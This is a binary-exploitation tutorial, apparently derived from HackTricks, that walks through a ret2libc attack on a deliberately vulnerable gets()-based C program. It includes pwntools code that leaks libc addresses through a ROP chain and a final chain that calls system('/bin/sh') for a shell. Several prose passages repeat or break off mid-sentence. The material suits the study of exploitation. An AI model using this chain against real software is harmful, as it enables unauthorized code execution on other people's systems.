# Leaking libc address with ROP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0FEE0429B1BBF9E0`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2lib/rop-leaking-libc-address/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2lib/rop-leaking-libc-address/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Find overflow offset 2. Find POP_RDI gadget, PUTS_PLT and MAIN gadgets 3. Use previous gadgets lo leak the memory address of puts or another libc function and find the libc version (donwload it) 4. With the library, calculate the ROP and exploit it

## Concept

1. Find overflow offset 2. Find POP_RDI gadget, PUTS_PLT and MAIN gadgets 3. Use previous gadgets lo leak the memory address of puts or another libc function and find the libc version (donwload it) 4. With the library, calculate the ROP and exploit it

## Objective

Reproduce the documented solution for Leaking libc address with ROP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code
- Code (command 2)
- 1- Finding the offset
- 1- Finding the offset (command 2)

## Tools

python, pwntools, gdb, objdump, file, git

## Phases

### analysis: Code

Filename: vuln.c

```c
#include 

int main() {
    char buffer[32];
    puts("Simple ROP.\n");
    gets(buffer);

    return 0;
}
```

### analysis: Code (command 2)

Filename: vuln.c

```bash
gcc -o vuln vuln.c -fno-stack-protector -no-pie
```

### analysis: 1- Finding the offset

The template need an offset before continuing with the exploit. If any is provided it will execute the necessary code to find it (by default OFFSET = ""): Execute python template.py a GDB console will be opened with the program being crashed. Inside that GDB console execute x/wx $rsp to get the bytes that were going to overwrite the RIP. Finally get the offset using a python console: After finding the offset (in this case 40) change the OFFSET variable inside the template using that value.\ OFFS

```bash
###################
### Find offset ###
###################
OFFSET = ""#"A"*72
if OFFSET == "":
    gdb.attach(p.pid, "c") #Attach and continue
    payload = cyclic(1000)
    print(r.clean())
    r.sendline(payload)
    #x/wx $rsp -- Search for bytes that crashed the application
    #cyclic_find(0x6161616b) # Find the offset of those bytes
    return
```

### analysis: 1- Finding the offset (command 2)

The template need an offset before continuing with the exploit. If any is provided it will execute the necessary code to find it (by default OFFSET = ""): Execute python template.py a GDB console will be opened with the program being crashed. Inside that GDB console execute x/wx $rsp to get the bytes that were going to overwrite the RIP. Finally get the offset using a python console: After finding the offset (in this case 40) change the OFFSET variable inside the template using that value.\ OFFS

```python
from pwn import *
cyclic_find(0x6161616b)
```

### analysis: 2- Finding Gadgets

Now we need to find ROP gadgets inside the binary. This ROP gadgets will be useful to call putsto find the libc being used, and later to launch the final exploit. The PUTS_PLT is needed to call the function puts.\ The MAIN_PLT is needed to call the main function again after one interaction to exploit the overflow again (infinite rounds of exploitation). It is used at the end of each ROP to call the program again.\ The POP\_RDI is needed to pass a parameter to the called function. In this step yo

```python
PUTS_PLT = elf.plt['puts'] #PUTS_PLT = elf.symbols["puts"] # This is also valid to call puts
MAIN_PLT = elf.symbols['main']
POP_RDI = (rop.find_gadget(['pop rdi', 'ret']))[0] #Same as ROPgadget --binary vuln | grep "pop rdi"
RET = (rop.find_gadget(['ret']))[0]

log.info("Main start: " + hex(MAIN_PLT))
log.info("Puts plt: " + hex(PUTS_PLT))
log.info("pop rdi; ret  gadget: " + hex(POP_RDI))
```

### analysis: 3- Finding libc library

Now is time to find which version of the libc library is being used. To do so we are going to leak the address in memory of the function putsand then we are going to search in which library version the puts version is in that address. To do so, the most important line of the executed code is: This will send some bytes util overwriting the RIP is possible: OFFSET.\ Then, it will set the address of the gadget POP_RDI so the next address (FUNC_GOT) will be saved in the RDI registry. This is because

```python
def get_addr(func_name):
    FUNC_GOT = elf.got[func_name]
    log.info(func_name + " GOT @ " + hex(FUNC_GOT))
    # Create rop chain
    rop1 = OFFSET + p64(POP_RDI) + p64(FUNC_GOT) + p64(PUTS_PLT) + p64(MAIN_PLT)

    #Send our rop-chain payload
    #p.sendlineafter("dah?", rop1) #Interesting to send in a specific moment
    print(p.clean()) # clean socket buffer (read all and print)
    p.sendline(rop1)

    #Parse leaked address
    recieved = p.recvline().strip()
    leak = u64(recieved.ljust(8, "\x00"))
    log.info("Leaked libc address,  "+func_name+": "+ hex(leak))
    #If not libc yet, stop here
    if libc != "":
        libc.address = leak - libc.symbols[func_name] #Save libc base
        log.info("libc base @ %s" % hex(libc.address))
    
    return hex(leak)

get_addr("puts") #Search for puts address in memmory to obtains libc base
if libc == "":
    print("Find the libc library and continue with the exploit... (https://libc.blukat.me/)")
    p.interactive()
```

### analysis: 3- Finding libc library (command 2)

Now is time to find which version of the libc library is being used. To do so we are going to leak the address in memory of the function putsand then we are going to search in which library version the puts version is in that address. To do so, the most important line of the executed code is: This will send some bytes util overwriting the RIP is possible: OFFSET.\ Then, it will set the address of the gadget POP_RDI so the next address (FUNC_GOT) will be saved in the RDI registry. This is because

```python
rop1 = OFFSET + p64(POP_RDI) + p64(FUNC_GOT) + p64(PUTS_PLT) + p64(MAIN_PLT)
```

### analysis: 3.2- Searching for libc version (2)

You can also do: $ git clone https://github.com/niklasb/libc-database.git $ cd libc-database $ ./get This will take some time, be patient.\ For this to work we need: Libc symbol name: puts Leaked libc adddress: 0x7ff629878690 We can figure out which libc that is most likely used. We get 2 matches (you should try the second one if the first one is not working). Download the first one: Copy the libc from libs/libc6_2.23-0ubuntu10_amd64/libc-2.23.so to our working directory.

```bash
./find puts 0x7ff629878690
ubuntu-xenial-amd64-libc6 (id libc6_2.23-0ubuntu10_amd64)
archive-glibc (id libc6_2.23-0ubuntu11_amd64)
```

**Fallback:** if the first one is not working).

### analysis: 3.2- Searching for libc version (2) (command 2)

You can also do: $ git clone https://github.com/niklasb/libc-database.git $ cd libc-database $ ./get This will take some time, be patient.\ For this to work we need: Libc symbol name: puts Leaked libc adddress: 0x7ff629878690 We can figure out which libc that is most likely used. We get 2 matches (you should try the second one if the first one is not working). Download the first one: Copy the libc from libs/libc6_2.23-0ubuntu10_amd64/libc-2.23.so to our working directory.

```bash
./download libc6_2.23-0ubuntu10_amd64
Getting libc6_2.23-0ubuntu10_amd64
  -> Location: http://security.ubuntu.com/ubuntu/pool/main/g/glibc/libc6_2.23-0ubuntu10_amd64.deb
  -> Downloading package
  -> Extracting package
  -> Package saved to libs/libc6_2.23-0ubuntu10_amd64
```

**Fallback:** if the first one is not working).

### exploitation: 4- Finding based libc address & exploiting

At this point we should know the libc library used. As we are exploiting a local binary I will use just:/lib/x86_64-linux-gnu/libc.so.6 So, at the beginning of template.py change the libc variable to: libc = ELF("/lib/x86_64-linux-gnu/libc.so.6") #Set library path when know it Giving the path to the libc library the rest of the exploit is going to be automatically calculated. Inside the get_addrfunction the base address of libc is going to be calculated: {% hint style="info" %} Note that final l

```python
if libc != "":
    libc.address = leak - libc.symbols[func_name] #Save libc base
    log.info("libc base @ %s" % hex(libc.address))
```

### exploitation: 4- Finding based libc address & exploiting (command 2)

At this point we should know the libc library used. As we are exploiting a local binary I will use just:/lib/x86_64-linux-gnu/libc.so.6 So, at the beginning of template.py change the libc variable to: libc = ELF("/lib/x86_64-linux-gnu/libc.so.6") #Set library path when know it Giving the path to the libc library the rest of the exploit is going to be automatically calculated. Inside the get_addrfunction the base address of libc is going to be calculated: {% hint style="info" %} Note that final l

```python
BINSH = next(libc.search("/bin/sh")) - 64 #Verify with find /bin/sh
SYSTEM = libc.sym["system"]
EXIT = libc.sym["exit"]

log.info("bin/sh %s " % hex(BINSH))
log.info("system %s " % hex(SYSTEM))
```

### exploitation: 4- Finding based libc address & exploiting (command 3)

At this point we should know the libc library used. As we are exploiting a local binary I will use just:/lib/x86_64-linux-gnu/libc.so.6 So, at the beginning of template.py change the libc variable to: libc = ELF("/lib/x86_64-linux-gnu/libc.so.6") #Set library path when know it Giving the path to the libc library the rest of the exploit is going to be automatically calculated. Inside the get_addrfunction the base address of libc is going to be calculated: {% hint style="info" %} Note that final l

```python
rop2 = OFFSET + p64(POP_RDI) + p64(BINSH) + p64(SYSTEM) + p64(EXIT)

p.clean()
p.sendline(rop2)

#### Interact with the shell #####
p.interactive() #Interact with the conenction
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2lib/rop-leaking-libc-address/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2lib/rop-leaking-libc-address/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
